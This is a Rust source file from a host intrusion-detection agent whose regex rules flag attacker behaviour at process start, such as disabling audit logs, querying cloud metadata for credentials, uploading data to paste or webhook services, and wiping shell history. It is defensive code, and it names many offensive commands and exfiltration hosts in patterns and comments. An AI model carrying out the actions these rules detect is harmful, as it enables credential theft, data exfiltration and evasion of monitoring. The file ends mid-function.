//! Behaviour patterns at process start (agent 0.9.5, purple-team test 2026-12-01). Each check only looks at the
//! started program, its command line and its ancestry – nothing is blocked. New rules run in a trial phase on the
//! central server first (shadow) before they alert.
//!
//! - script started by an interpreter from a temporary folder (`sh /tmp/x.png`) – the execution guard only sees binaries
//! - switching off logging or security services (auditd, journald, firewall, fail2ban …)
//! - reading another process's memory via /proc/<pid>/mem
//! - hunting for credentials (cloud metadata credentials, key/credential files)
//! - discovering installed security software
//! - uploading files to paste/file-drop services or chat webhooks, ad-hoc web servers, browser databases
//! - a burst of discovery commands in one session (single commands are everyday admin work)
//!
//! 0.9.8 (behaviour instead of command text): traps on any signal, shell history switched off or wiped, logging
//! daemons killed or the journal vacuumed to nothing, `systemd-run` timers, preloaded libraries from odd places,
//! recursive searches for passwords over whole top-level folders, more discovery variants with VM/privilege checks
//! weighted twice.

use std::collections::HashMap;
use std::sync::{Mutex, OnceLock};
use std::time::{Duration, Instant};

use regex::Regex;

use crate::proc::Info;

fn re(cell: &'static OnceLock<Regex>, pat: &str) -> &'static Regex {
    cell.get_or_init(|| Regex::new(pat).unwrap())
}

fn base(s: &str) -> &str {
    s.rsplit('/').next().unwrap_or(s)
}

const TMP: &[&str] = &["/tmp/", "/var/tmp/", "/dev/shm/"];
const INTERPRETERS: &[&str] = &["sh", "bash", "dash", "zsh", "ksh", "ash", "busybox", "perl", "ruby", "php", "node", "lua"];

fn interpreter(name: &str) -> bool {
    INTERPRETERS.contains(&name) || (name.starts_with("python") && name[6..].chars().all(|c| c.is_ascii_digit() || c == '.'))
        || (name.starts_with("php") && name[3..].chars().all(|c| c.is_ascii_digit() || c == '.'))
}

/// Script file an interpreter was started with, if it lies in a temporary folder. `cwd` resolves relative paths.
/// Excluded: well-known installer/automation work folders (apt, Ansible, Vagrant, cloud-init, mkinitramfs, systemd).
pub fn tmp_script(p: &Info, cwd: Option<&str>) -> Option<String> {
    let exe = base(&p.exe);
    if !interpreter(exe) && !interpreter(&p.comm) {
        return None;
    }
    // by the program, not the name: a link named `php` to perl (`perl -l` runs the script) must not pass (review
    // 07.12.2026); the name only if no program was recorded
    let php = if exe.is_empty() { p.comm.starts_with("php") } else { exe.starts_with("php") };
    let mut args = p.cmdline.split_whitespace().skip(1).peekable();
    // skip interpreter options (`-e`/`-c` run inline code – no script file)
    while let Some(a) = args.peek() {
        if *a == "-c" || *a == "-e" || *a == "-m" || *a == "-r" {
            return None;
        }
        // 0.9.13: `php -l file` only checks the syntax, nothing of the file runs (live: deploy checks of uploaded files);
        // perl/ruby/bash also know `-l`, but there it does not stop the script from running
        if php && (*a == "-l" || *a == "--syntax-check") {
            return None;
        }
        if a.starts_with('-') {
            args.next();
            continue;
        }
        break;
    }
    let script = args.next()?;
    let full = if script.starts_with('/') {
        script.to_string()
    } else if let Some(d) = cwd.filter(|d| TMP.iter().any(|t| format!("{d}/").starts_with(t))) {
        format!("{}/{}", d.trim_end_matches('/'), script.trim_start_matches("./"))
    } else {
        return None;
    };
    if !TMP.iter().any(|t| full.starts_with(t)) {
        return None;
    }
    const WORK: &[&str] = &["/tmp/apt-", "/tmp/.ansible", "/tmp/ansible", "/tmp/vagrant", "/var/tmp/mkinitramfs", "/tmp/mkinitramfs", "/tmp/systemd-private-",
        "/tmp/cloud-init", "/var/tmp/cloud-init", "/tmp/tmp.", "/tmp/.mount_", "/tmp/snap-private-tmp/", "/tmp/dpkg-"];
    if WORK.iter().any(|w| full.starts_with(w)) {
        return None;
    }
    Some(full)
}

/// A signal that only asks a daemon to reopen its logs or reload (`systemctl kill -s HUP rsyslog.service` from
/// logrotate, `killall -HUP rsyslogd`, `pkill -USR1 …`) – not an attempt to stop it
fn benign_signal(c: &str) -> bool {
    static R: OnceLock<Regex> = OnceLock::new();
    re(&R, r"(?i)(\s-s\s*|\s--signal[= ]\s*|\s-)(sig)?(hup|usr1|usr2|cont|winch|1|10|12|0)(\s|$)").is_match(c)
}

/// Switching off logging or a security service. Returns what was switched off.
pub fn impairment(cmd: &str) -> Option<&'static str> {
    static AUDIT: OnceLock<Regex> = OnceLock::new();
    static VACUUM: OnceLock<Regex> = OnceLock::new();
    let c = cmd.trim();
    if re(&AUDIT, r"\bauditctl\s+(-D\b|-e\s*0\b)").is_match(c) {
        return Some("audit rules deleted or auditing switched off");
    }
    // A6: the names come from the one guard list (`guards.rs`) – old names keep the old loose pattern, new ones a strict one
    if [crate::guards::svc_loose(), crate::guards::svc_strict()].iter().any(|r| r.find(c).is_some_and(|m| !benign_signal(m.as_str()))) {
        return Some("logging or security service stopped");
    }
    // `service X stop` (older format), OpenRC (`rc-service X stop`, `rc-update del X`), `/etc/init.d/X stop`
    if crate::guards::init_stop().is_match(c) || crate::guards::rc_del().is_match(c) {
        return Some("logging or security service stopped");
    }
    // 0.9.8: killing a logging/security daemon by name (killall, pkill, kill $(pidof …)) – a reload signal is routine
    if let Some(m) = crate::guards::kill().find(c) {
        if !benign_signal(m.as_str()) {
            return Some("logging or security service killed");
        }
    }
    // journal emptied on purpose: vacuum down to (almost) nothing – normal cleanups keep days or megabytes
    if re(&VACUUM, r#"\bjournalctl\s.*--vacuum-(time|size)[= ]\s*['"]?(0|1)(s|sec|b|k|K)?['"]?(\s|$)"#).is_match(c) {
        return Some("system journal deleted");
    }
    static FW: OnceLock<Regex> = OnceLock::new();
    if re(&FW, r"\bufw\s+disable\b|\b(ip6?tables)(\s+-w)?(\s+-t\s+filter)?\s+(-F|--flush)(\s+(INPUT|OUTPUT|FORWARD))?\s*$|\bnft\s+flush\s+ruleset\b|\bsetenforce\s+0\b|kernel\.randomize_va_space\s*=\s*0")
        .is_match(c)
    {
        return Some("firewall, SELinux or log retention switched off");
    }
    None
}

/// The logging/security service a stop or kill command is aimed at (`systemctl stop ufw` → "ufw"). Used as part of the
/// report key: one report per kind *and service* – stopping rsyslog must not hide stopping the firewall a minute later
/// (purple test 2026-12-04: `systemctl stop ufw` was swallowed by an earlier `systemctl stop rsyslog`).
pub fn impairment_target(cmd: &str) -> Option<String> {
    crate::guards::target()
        .find(cmd)
        .map(|m| m.as_str().trim_end_matches(".service").to_string())
}

/// Firewall managers that flush and rebuild their own rules all the time (ufw reload, fail2ban bans, Docker networks)
pub fn firewall_manager(chain: &[String]) -> bool {
    const M: &[&str] = &["ufw", "fail2ban-server", "fail2ban-client", "firewalld", "firewall-cmd", "dockerd", "docker-proxy", "netfilter-persis",
        "iptables-restor", "iptables-apply", "csf", "lfd", "crowdsec-firewal", "cs-firewall-bou", "kube-proxy", "containerd", "libvirtd", "podman", "netavark"];
    chain.iter().skip(1).any(|c| M.contains(&c.as_str()))
}

/// Reading or writing another process's memory through /proc (credential dumping, code injection)
pub fn proc_mem(cmd: &str) -> bool {
    static R: OnceLock<Regex> = OnceLock::new();
    re(&R, r#"/proc/(\d+|\$\{?\w+\}?|"\$\{?\w+\}?")/mem\b"#).is_match(cmd)
}

/// Credential hunting: (severity, what)
pub fn credential_hunt(cmd: &str) -> Option<(&'static str, &'static str)> {
    static META: OnceLock<Regex> = OnceLock::new();
    static FIND: OnceLock<Regex> = OnceLock::new();
    if re(&META, r"169\.254\.169\.254/latest/(meta-data/iam/security-credentials|api/token)|metadata\.google\.internal/computeMetadata/v1/instance/service-accounts")
        .is_match(cmd)
    {
        return Some(("high", "cloud metadata credentials requested"));
    }
    // databases found by their file signature (SQLite header) – collecting local data stores
    if cmd.contains("SQLite format 3") {
        return Some(("medium", "search for database files by signature"));
    }
    if re(&FIND, r#"^(\S*/)?(find|locate|plocate|mlocate|grep|egrep|rg)\s.*(id_rsa|id_ed25519|id_ecdsa|id_dsa|\.aws/credentials|\.aws/\*|-path\s+['"]?\*/\.aws|credentials['"]?\s|\.kube/config|\.git-credentials|\.docker/config\.json|\.pgpass|\.my\.cnf|\.netrc|wallet\.dat|\*\.pem|\*\.key\b|\*\.kdbx|\*\.ppk)"#)
        .is_match(cmd)
    {
        return Some(("medium", "search for key or credential files"));
    }
    if secret_grep(cmd) {
        return Some(("medium", "recursive search for passwords or keys in files"));
    }
    None
}

/// 0.9.8: searching file contents for passwords, keys or tokens recursively over a whole top-level folder (`grep -ri
/// password /`, `rg -i secret /home`, `find / -exec grep -l passw {} +`). Searching inside one application folder
/// (`grep -r password /etc/nginx`, `/var/www/shop`) is everyday admin work and stays silent – only broad roots count.
pub fn secret_grep(cmd: &str) -> bool {
    static GREP: OnceLock<Regex> = OnceLock::new();
    static FINDX: OnceLock<Regex> = OnceLock::new();
    static WORD: OnceLock<Regex> = OnceLock::new();
    const ROOTS: &[&str] = &["/", "/etc", "/home", "/root", "/var", "/opt", "/srv", "/usr", "~", "$HOME", "${HOME}"];
    let c = cmd.trim();
    let word = |s: &str| re(&WORD, r"(?i)passw|\bpwd\b|secret|api[_-]?key|\btoken|private key|credential").is_match(s);
    let root = |a: &str| {
        let a = a.trim_matches(['\'', '"']);
        ROOTS.contains(&if a.len() > 1 { a.trim_end_matches('/') } else { a })
    };
    let broad = |args: &[&str]| args.iter().any(|a| root(a));
    if let Some(m) = re(&GREP, r"^(\S*/)?(grep|egrep|fgrep|rg|ag|ack)\s").find(c) {
        let prog = base(m.as_str().trim());
        let args: Vec<&str> = c.split_whitespace().skip(1).collect();
        // ripgrep, the silver searcher and ack search recursively by default
        let recursive = matches!(prog, "rg" | "ag" | "ack")
            || args.iter().any(|a| *a == "--recursive" || *a == "--dereference-recursive" || (a.starts_with('-') && !a.starts_with("--") && a.contains(['r', 'R'])));
        return recursive && word(c) && broad(&args);
    }
    // find over a broad root that runs grep on every file
    if let Some(cap) = re(&FINDX, r"^(\S*/)?find\s+(\S+)\s.*-exec\s+(\S*/)?(e|f)?grep\s").captures(c) {
        let root = cap.get(2).map(|x| x.as_str()).unwrap_or("");
        return word(c) && broad(&[root]);
    }
    false
}

/// Download-and-run one-liner: a script interpreter fetches something from the network and executes it in the same
/// command (`python3 -c 'import requests … os.system(…)'`, perl LWP + system) – a classic dropper
pub fn download_exec(cmd: &str) -> bool {
    static R: OnceLock<Regex> = OnceLock::new();
    static NET: OnceLock<Regex> = OnceLock::new();
    static RUN: OnceLock<Regex> = OnceLock::new();
    let c = cmd.to_ascii_lowercase();
    re(&R, r"(^|[\s/])(python[0-9.]*|perl|ruby|php[0-9.]*)\s+(-\S+\s+)*-(c|e|r)\s").is_match(&c)
        && re(&NET, r#"requests|urllib|urlopen|http\.client|httpx|lwp|net::http|open-uri|file_get_contents\(\s*['"]https?:|curl_exec"#).is_match(&c)
        && re(&RUN, r"os\.system|subprocess|os\.popen|\bexec\(|\bsystem\(|popen\(|chmod|shell_exec|passthru|`").is_match(&c)
}

const SECURITY_PRODUCTS: &[&str] = &["falcon", "crowdstrike", "sentinel", "cbagent", "carbonblack", "cylance", "sophos", "eset", "kaspersky", "mdatp", "defender",
    "wazuh", "ossec", "osquery", "auditd", "sysmon", "tyrosec", "clamav", "clamd", "falco", "aide", "tripwire", "rkhunter", "chkrootkit", "elastic-agent",
    "filebeat", "auditbeat", "crowdsec", "fail2ban", "lynis", "qualys", "tanium", "trend", "bitdefender", "avast", "avg", "comodo", "imunify"];

/// Product tokens: the fixed list plus the additions of the guard list (A6). Logging and firewall plumbing (rsyslog,
/// nftables …) is deliberately not part of it – listing those next to a security product is everyday admin work.
fn products() -> &'static [&'static str] {
    static P: OnceLock<Vec<&'static str>> = OnceLock::new();
    P.get_or_init(|| {
        let mut v: Vec<&'static str> = SECURITY_PRODUCTS.to_vec();
        for t in crate::guards::discovery_extra() {
            if !v.contains(t) {
                v.push(t);
            }
        }
        v
    })
}

/// Security software discovery without process context (strict: see `security_discovery_in`)
pub fn security_discovery(cmd: &str) -> bool {
    security_discovery_in(cmd, &[], false)
}

/// Security software discovery: grep/ps/pgrep/systemctl … for at least two security products in one command.
/// 0.9.13: `systemctl is-active|is-enabled|is-failed|status|show <units>` asks for the state of services the caller already
/// knows by name and is exempt only if (a) none of the named units is a security/logging product, or (b) a scheduled or
/// monitoring job runs it (cron/anacron/run-parts, a monitoring agent, or a systemd service/timer without a login in the
/// chain) and no web server is involved. Interactive, SSH and web chains are judged like 0.9.12. A pipe into grep after an
/// exempt query is judged on its own.
pub fn security_discovery_in(cmd: &str, chain: &[String], web: bool) -> bool {
    let c = cmd.to_ascii_lowercase();
    let first = base(c.split_whitespace().next().unwrap_or(""));
    let exempt = first == "systemctl"
        && systemctl_state_units(&c).is_some_and(|units| {
            !units.iter().any(|u| products().iter().any(|p| u.contains(p))) || (!web && scheduled_or_monitoring(chain))
        });
    let (c, first) = if exempt {
        match c.split_once('|') {
            Some((_, rest)) => (rest.trim().to_string(), base(rest.split_whitespace().next().unwrap_or("")).to_string()),
            None => return false,
        }
    } else {
        (c.clone(), first.to_string())
    };
    let lister = matches!(first.as_str(), "grep" | "egrep" | "pgrep" | "ps" | "pidof" | "systemctl" | "ls" | "find" | "dpkg" | "rpm")
        || c.contains("| grep") || c.contains("|grep") || c.contains("| egrep");
    lister && products().iter().filter(|p| c.contains(*p)).count() >= 2
}

/// Units of `systemctl [options] is-active|is-enabled|is-failed|status|show <unit> …` (at least one), else None
fn systemctl_state_units(c: &str) -> Option<Vec<&str>> {
    let head = c.split('|').next().unwrap_or("");
    let mut words = head.split_whitespace().skip(1).filter(|w| !w.starts_with('-'));
    if !matches!(words.next(), Some("is-active" | "is-enabled" | "is-failed" | "status" | "show")) {
        return None;
    }
    let units: Vec<&str> = words.collect();
    (!units.is_empty()).then_some(units)
}

/// Started by a scheduler or a monitoring agent, or by a systemd service/timer – never with a login (SSH, console, su,
/// sudo, terminal multiplexer or emulator) in the chain. `chain[0]` is the process itself.
pub(crate) fn scheduled_or_monitoring(chain: &[String]) -> bool {
    const SCHED: &[&str] = &["cron", "crond", "anacron", "run-parts"];
    const MON: &[&str] = &["check_mk_agent", "zabbix_agentd", "zabbix_agent2", "nagios", "nrpe", "icinga2", "netdata", "telegraf", "munin-node", "node_exporter"];
    let rest = chain.get(1..).unwrap_or(&[]);
    let login = |c: &str| {
        matches!(c, "sshd" | "sshd-session" | "login" | "su" | "sudo" | "dropbear" | "mosh-server" | "agetty" | "xterm" | "konsole")
            || c.starts_with("tmux") || c.starts_with("screen") || c.contains("terminal")
    };
    if rest.iter().any(|c| login(c)) {
        return false;
    }
    rest.iter().any(|c| SCHED.contains(&c.as_str()) || MON.contains(&c.as_str())) || rest.last().is_some_and(|c| c == "systemd")
}

/// Data leaving via upload services/webhooks, ad-hoc web servers, browser credential databases: (rule, severity, what)
pub fn exfil(cmd: &str) -> Option<(&'static str, &'static str, &'static str)> {
    static UP: OnceLock<Regex> = OnceLock::new();
    static SRV: OnceLock<Regex> = OnceLock::new();
    static BROWSER: OnceLock<Regex> = OnceLock::new();
    let c = cmd.to_ascii_lowercase();
    let tool = c.contains("curl") || c.contains("wget") || c.contains("python") || c.contains("rclone");
    if tool
        && re(&UP, r"(discord(app)?\.com/api/webhooks/|api\.telegram\.org/bot|hooks\.slack\.com/services/|file\.io|transfer\.sh|0x0\.st|bashupload\.com|temp\.sh|oshi\.at|anonfiles|gofile\.io|pastebin\.com/api|paste\.ee|termbin\.com|webhook\.site|pipedream\.net|requestbin|ngrok-free\.app|filebin\.net|catbox\.moe)")
            .is_match(&c)
    {
        return Some(("exfil_upload", "high", "upload to a file-drop, paste or chat-webhook service"));
    }
    if re(&SRV, r"python[0-9.]*\s+(-\S+\s+)*-m\s+(http\.server|simplehttpserver|uploadserver)\b|\bphp[0-9.]*\s+-s\s+(0\.0\.0\.0|\[::\]|[a-z0-9.-]+):\d+|\bbusybox\s+httpd\b|\bruby\s+-run\s+-e\s*httpd")
        .is_match(&c)
        && !loopback_only(&c)
    {
        return Some(("adhoc_webserver", "medium", "ad-hoc web server started (file sharing out of a folder)"));
    }
    if re(&BROWSER, r"(places\.sqlite|cookies\.sqlite|logins\.json|key[34]\.db|login data|/\.mozilla/firefox/|/\.config/(google-chrome|chromium)/)").is_match(&c)
        && !c.starts_with("firefox") && !c.contains("/firefox ") && !c.contains("chrome --")
    {
        return Some(("browser_data", "medium", "browser profile/credential database accessed"));
    }
    None
}

/// 0.9.13: the ad-hoc web server only listens on the loopback interface (`php -S 127.0.0.1:8100 …`, `python3 -m
/// http.server --bind 127.0.0.1`) – unreachable from outside, nothing can be taken away through it (live: local
/// development/build server). `c` is lower case.
fn loopback_only(c: &str) -> bool {
    static PHP: OnceLock<Regex> = OnceLock::new();
    static BIND: OnceLock<Regex> = OnceLock::new();
    let lo = |h: &str| {
        h == "localhost" || h == "[::1]" || h == "::1" || (h.starts_with("127.") && h[4..].chars().all(|x| x.is_ascii_digit() || x == '.'))
    };
    if let Some(m) = re(&PHP, r"\bphp[0-9.]*\s+-s\s+(\S+):\d+").captures(c) {
        return lo(&m[1]);
    }
    // python http.server/uploadserver (--bind/-b), busybox httpd (-p ip:port), ruby -run httpd (--bind-address)
    let hosts: Vec<String> = re(&BIND, r"(?:\s--bind(?:-address)?[= ]|\s-b\s*)(\S+)|\s-p\s+(\S+):\d+")
        .captures_iter(c)
        .map(|m| m.get(1).or(m.get(2)).map(|x| x.as_str().to_string()).unwrap_or_default())
        .collect();
    !hosts.is_empty() && hosts.iter().all(|h| lo(h))
}

/// Timestomping: `touch` with an absolute date long ago or a reference file in a system folder (builds and installers
/// use relative times; installer ancestry is excluded by the caller)
pub fn timestomp(cmd: &str) -> Option<&'static str> {
    static OLD: OnceLock<Regex> = OnceLock::new();
    static REF: OnceLock<Regex> = OnceLock::new();
    static TOUCH: OnceLock<Regex> = OnceLock::new();
    let c = cmd.trim();
    if !re(&TOUCH, r"^(\S*/)?touch\s").is_match(c) {
        return None;
    }
    if re(&OLD, r#"\s-[acm]*(t\s*['"]?(19\d\d|200\d|201[0-4])|d\s*['"]?(19\d\d|200\d|201[0-4]|@0\b))|--date[= ]['"]?(19\d\d|200\d|201[0-4]|@0\b)"#).is_match(c) {
        return Some("file time set to a date long ago");
    }
    if re(&REF, r"\s(-r|--reference[= ])\s*/(bin|sbin|usr/bin|usr/sbin|etc|lib)/").is_match(c) {
        return Some("file time copied from a system file");
    }
    None
}

/// Secret files packed into an archive (tar/zip/gzip/7z or Python's archive modules): user database, SSH keys,
/// shell history, cloud credentials, web app configuration with database passwords
pub fn sensitive_archive(cmd: &str) -> bool {
    static PACK: OnceLock<Regex> = OnceLock::new();
    let c = cmd.to_ascii_lowercase();
    let packer = re(&PACK, r"^(\S*/)?(tar|zip|7z|7za|gzip|bzip2|xz|zstd|rar)\s|python[0-9.]*\s+(-\S+\s+)*-c\s.*\b(gzip|zipfile|tarfile|bz2|lzma)\b").is_match(&c);
    packer && secret_path(&c)
}

/// A path or command text (lower case) that names a secret file: user database, SSH keys, shell history, cloud credentials, web app
/// configuration with database passwords, auth logs, mail spool. The one list behind `sensitive_archive` and the 0.9.17 rules
/// `file_upload` and `archive_chain` (`extra.rs`).
pub fn secret_path(c: &str) -> bool {
    static SECRET: OnceLock<Regex> = OnceLock::new();
    re(&SECRET, r"(/etc/(passwd|shadow|sudoers|gshadow)\b|/\.ssh/(id_|authorized_keys)|\.bash_history|/\.aws/credentials|wp-config\.php|/\.env\b|\.git-credentials|\.pgpass|\.my\.cnf|/var/log/(wtmp|btmp|lastlog|auth\.log|secure|messages)\b|/var/(spool/)?mail/)")
        .is_match(c)
}

/// Output file of a tar/zip/7z call (`tar -czf X …`, `tar czf X …`, `tar --file=X`, `zip [-opts] X …`, `7z a X …`)
pub fn archive_target(cmd: &str) -> Option<String> {
    let mut it = cmd.split_whitespace();
    let prog = base(it.next()?);
    let args: Vec<&str> = it.collect();
    match prog {
        "tar" => {
            for (i, a) in args.iter().enumerate() {
                if let Some(v) = a.strip_prefix("--file=") {
                    return Some(v.to_string());
                }
                if *a == "--file" {
                    return args.get(i + 1).map(|v| v.to_string());
                }
                // short options with f as the last letter (-czf X, -f X) or old style as the first word (czf X)
                let short = match a.strip_prefix('-') {
                    Some(o) if !o.starts_with('-') => Some(o),
                    None if i == 0 => Some(*a),
                    _ => None,
                };
                if short.is_some_and(|o| !o.is_empty() && o.chars().all(|c| c.is_ascii_alphabetic()) && o.ends_with('f')) {
                    return args.get(i + 1).map(|v| v.to_string());
                }
            }
            None
        }
        "zip" => args.iter().find(|a| !a.starts_with('-')).map(|v| v.to_string()),
        "7z" | "7za" | "7zz" => {
            let mut w = args.iter().filter(|a| !a.starts_with('-'));
            if w.next() == Some(&"a") {
                w.next().map(|v| v.to_string())
            } else {
                None
            }
        }
        _ => None,
    }
}

/// 0.9.13: a backup job, not packing for exfiltration – the archive goes to a backup folder (`/var/backups/…` always,
/// any folder with "backup" in its path when cron/anacron/run-parts started it), never to a temporary, home or web
/// folder. Trial phase: `tar -czf /var/backups/<app>/<date>/config.tar.gz … .env …` from cron. Web context stays reported
/// (decided by the caller).
pub fn backup_archive(cmd: &str, chain: &[String]) -> bool {
    let Some(t) = archive_target(cmd.trim()) else { return false };
    let t = t.trim_matches(['\'', '"']).to_ascii_lowercase();
    if !t.starts_with('/') || t.contains("/../") || t.contains("/./") || t.contains('$') || t.contains('`') {
        return false;
    }
    const NO: &[&str] = &["/tmp/", "/var/tmp/", "/dev/shm/", "/run/", "/var/www/", "/srv/www/", "/home/", "/usr/share/nginx/"];
    if NO.iter().any(|d| t.starts_with(d)) || ["/public_html/", "/htdocs/", "/httpdocs/", "/public/", "/wp-content/"].iter().any(|d| t.contains(d)) {
        return false;
    }
    let dir = t.rsplit_once('/').map(|(d, _)| d).unwrap_or("");
    let cron = chain.iter().skip(1).any(|c| matches!(c.as_str(), "cron" | "crond" | "anacron" | "run-parts"));
    t.starts_with("/var/backups/") || (cron && dir.contains("backup"))
}

/// `trap` definitions in a command line: (action, signals). The action is the quoted string or the single word after
/// `trap`; the signals are the words after it (any signal or shell event: EXIT, INT, SIGINT, TERM, HUP, USR1, DEBUG,
/// RETURN, ERR, 0 …). `trap -p`, `trap -l`, resets (`trap - INT`) and ignores (`trap '' INT`) have no action.
fn traps(cmd: &str) -> Vec<(String, Vec<String>)> {
    static KW: OnceLock<Regex> = OnceLock::new();
    static SIG: OnceLock<Regex> = OnceLock::new();
    let mut out = Vec::new();
    for m in re(&KW, r"(^|[\s;&|(`])trap\s+(--\s+)?").find_iter(cmd) {
        let rest = &cmd[m.end()..];
        let (action, after) = match rest.chars().next() {
            Some(q @ ('\'' | '"')) => match rest[1..].find(q) {
                Some(i) => (&rest[1..1 + i], &rest[2 + i..]),
                None => continue,
            },
            Some(_) => {
                let i = rest.find(char::is_whitespace).unwrap_or(rest.len());
                (&rest[..i], &rest[i..])
            }
            None => continue,
        };
        if action.trim().is_empty() || action.starts_with('-') {
            continue;
        }
        let mut sigs = Vec::new();
        for w in after.split_whitespace() {
            let end = w.find([';', '&', '|', ')']).unwrap_or(w.len());
            let s = w[..end].to_ascii_lowercase();
            if !re(&SIG, r"^(sig)?([a-z]{2,8}[0-9]?|rtmin(\+[0-9]+)?|rtmax(-[0-9]+)?|[0-9]{1,2})$").is_match(&s) {
                break;
            }
            sigs.push(s);
            if end < w.len() {
                break;
            }
        }
        if !sigs.is_empty() {
            out.push((action.to_string(), sigs));
        }
    }
    out
}

/// A single `&` (background job), not `&&`, `>&`, `&>`
fn backgrounds(s: &str) -> bool {
    let b = s.as_bytes();
    (0..b.len()).any(|i| b[i] == b'&' && (i == 0 || (b[i - 1] != b'&' && b[i - 1] != b'>')) && b.get(i + 1).is_none_or(|n| *n != b'&' && *n != b'>'))
}

/// `trap` that runs a payload on any signal or shell event (0.9.8: not only EXIT/DEBUG). The action must do something a
/// cleanup trap never does: start something detached (`nohup`, `&`), reach the network, decode or run inline code, or
/// execute a file from a temporary folder. `trap 'rm -f /tmp/x' EXIT`, `trap cleanup INT TERM`, `trap 'kill $pid' INT`
/// and logging error traps stay silent. Appending to a file only counts for traps that run before every command
/// (DEBUG/RETURN – command capture).
pub fn trap_payload(cmd: &str) -> bool {
    static PAY: OnceLock<Regex> = OnceLock::new();
    static CAPTURE: OnceLock<Regex> = OnceLock::new();
    traps(cmd).iter().any(|(action, sigs)| {
        let a = action.to_ascii_lowercase();
        let every_cmd = sigs.iter().any(|s| s == "debug" || s == "return");
        re(&PAY, r"\bnohup\b|\bsetsid\b|(^|[\s;&|(`])(curl|wget|nc|ncat|netcat|socat|telnet)\s|/dev/(tcp|udp)/|\bbase64\b|\b(python[0-9.]*|perl|ruby|php[0-9.]*)\s+(-\S+\s+)*-[ce]\s|(^\s*|[;&|(`]\s*)(exec\s+)?((sh|bash|dash|zsh|ksh|source|\.|python[0-9.]*|perl)\s+)?(/tmp|/var/tmp|/dev/shm)/")
            .is_match(&a)
            || backgrounds(&a)
            || (every_cmd && re(&CAPTURE, r">>|\btee\b|\blogger\b").is_match(&a))
    })
}

/// 0.9.19: process chain of an interactive administrator session that switched user: an SSH daemon AND `su`/`sudo`/`doas`/`login`
/// in the chain, and no web server, PHP or CGI process in it (those make it a web request). Pass the `trusted_chain` (forgeable plain comm names must not lower a rating).
pub fn admin_session_chain(chain: &[String]) -> bool {
    let has = |names: &[&str]| chain.iter().any(|c| names.contains(&c.as_str()));
    // pass `proc::trusted_chain`: a link that is not tied to a system program is `?name` and vouches for nothing, so `sshd` and
    // `su`/`sudo` must stand there WITHOUT the `?` (a forged ancestor never counts). Plain interactive shells between them are
    // `?bash` in every real chain (an interpreter without a script has no program identity) and do no harm: the web server
    // check below also looks at `?name`.
    has(&["sshd", "sshd-session"])
        && has(&["su", "sudo", "doas", "runuser"])
        && !chain.iter().any(|c| {
            let l = c.to_ascii_lowercase();
            ["apache", "httpd", "nginx", "php", "lighttpd", "caddy", "gunicorn", "uwsgi", "node", "tomcat", "java", "cgi", "fcgi"].iter().any(|w| l.contains(w))
        })
}

/// Programs whose quoted arguments are only data (self-hit protection of history_tamper). Deliberately short: no `rg`
/// (`--pre` runs a command), no `awk`/`sed` (their program can run commands), no `logger`.
const TEXT_PROGRAMS: &[&str] = &["echo", "printf", "grep", "egrep", "fgrep"];

/// 0.9.19: the command line without the quoted arguments of text programs, so a check that only searches or prints the
/// patterns (`grep "history -c" f`) does not hit itself. Attackers write to history and shell startup files through exactly
/// such commands, so this is "self hit only" and in doubt nothing is cut out (the command is returned unchanged):
/// - every simple command (separated by `;` or a line break) must start with echo/printf/grep/egrep/fgrep,
/// - outside quotes no redirect (`<` `>`), pipe, `&`, parenthesis, backtick or `$(`; `$'..'` quoting, `eval`, `source` and
///   `. file` anywhere keep the command as it is,
/// - a double-quoted string with `$(`, a backtick or `${` is kept, a quote that is never closed too.
pub fn without_quoted_text(cmd: &str) -> String {
    static SHELL_C: OnceLock<Regex> = OnceLock::new();
    static NO_STRIP: OnceLock<Regex> = OnceLock::new();
    let whole = cmd.trim().to_string();
    if re(&NO_STRIP, r"\$'|\beval\b|\bsource\b|(^|[;&|(\s])\.\s").is_match(&whole) {
        return whole;
    }
    let (prefix, script) = match re(&SHELL_C, r"^((?:\S*/)?(?:ba|da|z|k|a)?sh(?:\s+-\S+)*?\s+-\S*c\s+)(.*)$").captures(&whole) {
        Some(c) => (c.get(1).map_or("", |m| m.as_str()).to_string(), c.get(2).map_or("", |m| m.as_str()).to_string()),
        None => (String::new(), whole.clone()),
    };
    // split into simple commands; anything that could redirect, chain or run code outside quotes: unchanged
    let mut segs: Vec<String> = vec![String::new()];
    let mut quote: Option<char> = None;
    let mut chars = script.chars().peekable();
    while let Some(ch) = chars.next() {
        let cur = segs.last_mut().unwrap();
        match quote {
            Some(q) => {
                cur.push(ch);
                if ch == '\\' && q == '"' {
                    if let Some(n) = chars.next() {
                        cur.push(n);
                    }
                } else if ch == q {
                    quote = None;
                }
            }
            None => match ch {
                '\'' | '"' => {
                    quote = Some(ch);
                    cur.push(ch);
                }
                '\\' => {
                    cur.push(ch);
                    if let Some(n) = chars.next() {
                        cur.push(n);
                    }
                }
                ';' | '\n' => segs.push(String::new()),
                '<' | '>' | '|' | '&' | '(' | ')' | '`' => return whole,
                '$' if matches!(chars.peek(), Some('(' | '{' | '\'')) => return whole,
                _ => cur.push(ch),
            },
        }
    }
    if quote.is_some() {
        return whole;
    }
    let mut out = prefix;
    for (i, seg) in segs.iter().enumerate() {
        if seg.trim().is_empty() {
            continue;
        }
        let first = seg.split_whitespace().next().unwrap_or("");
        if !TEXT_PROGRAMS.contains(&first) {
            return whole;
        }
        if i > 0 {
            out.push(';');
        }
        out.push_str(&strip_quoted(seg));
    }
    out
}

/// Quoted strings of one text command replaced by `""`; a double-quoted string with code inside stays
fn strip_quoted(seg: &str) -> String {
    let mut out = String::new();
    let mut chars = seg.chars().peekable();
    while let Some(ch) = chars.next() {
        if ch != '\'' && ch != '"' {
            out.push(ch);
            continue;
        }
        let mut body = String::new();
        let mut closed = false;
        while let Some(c) = chars.next() {
            if c == '\\' && ch == '"' {
                body.push(c);
                if let Some(n) = chars.next() {
                    body.push(n);
                }
            } else if c == ch {
                closed = true;
                break;
            } else {
                body.push(c);
            }
        }
        let runs_code = ch == '"' && (body.contains("$(") || body.contains('`') || body.contains("${"));
        if closed && !runs_code {
            out.push_str(" \"\" ");
        } else {
            out.push(ch);
            out.push_str(&body);
            if closed {
                out.push(ch);
            }
        }
    }
    out
}

/// 0.9.8: shell history switched off or wiped by command (`history -c`, `unset HISTFILE`, `HISTFILE=/dev/null`,
/// `HISTSIZE=0`, `set +o history`, truncating `> ~/.bash_history`, a link to /dev/null, shred/truncate of the file).
/// These are shell builtins – visible when they are part of a command line (`sh -c '…'`, scripts passed inline).
/// Appending (`>>`) and reading the history are not tampering.
pub fn history_tamper(cmd: &str) -> Option<&'static str> {
    history_tamper_plain(cmd).or_else(|| {
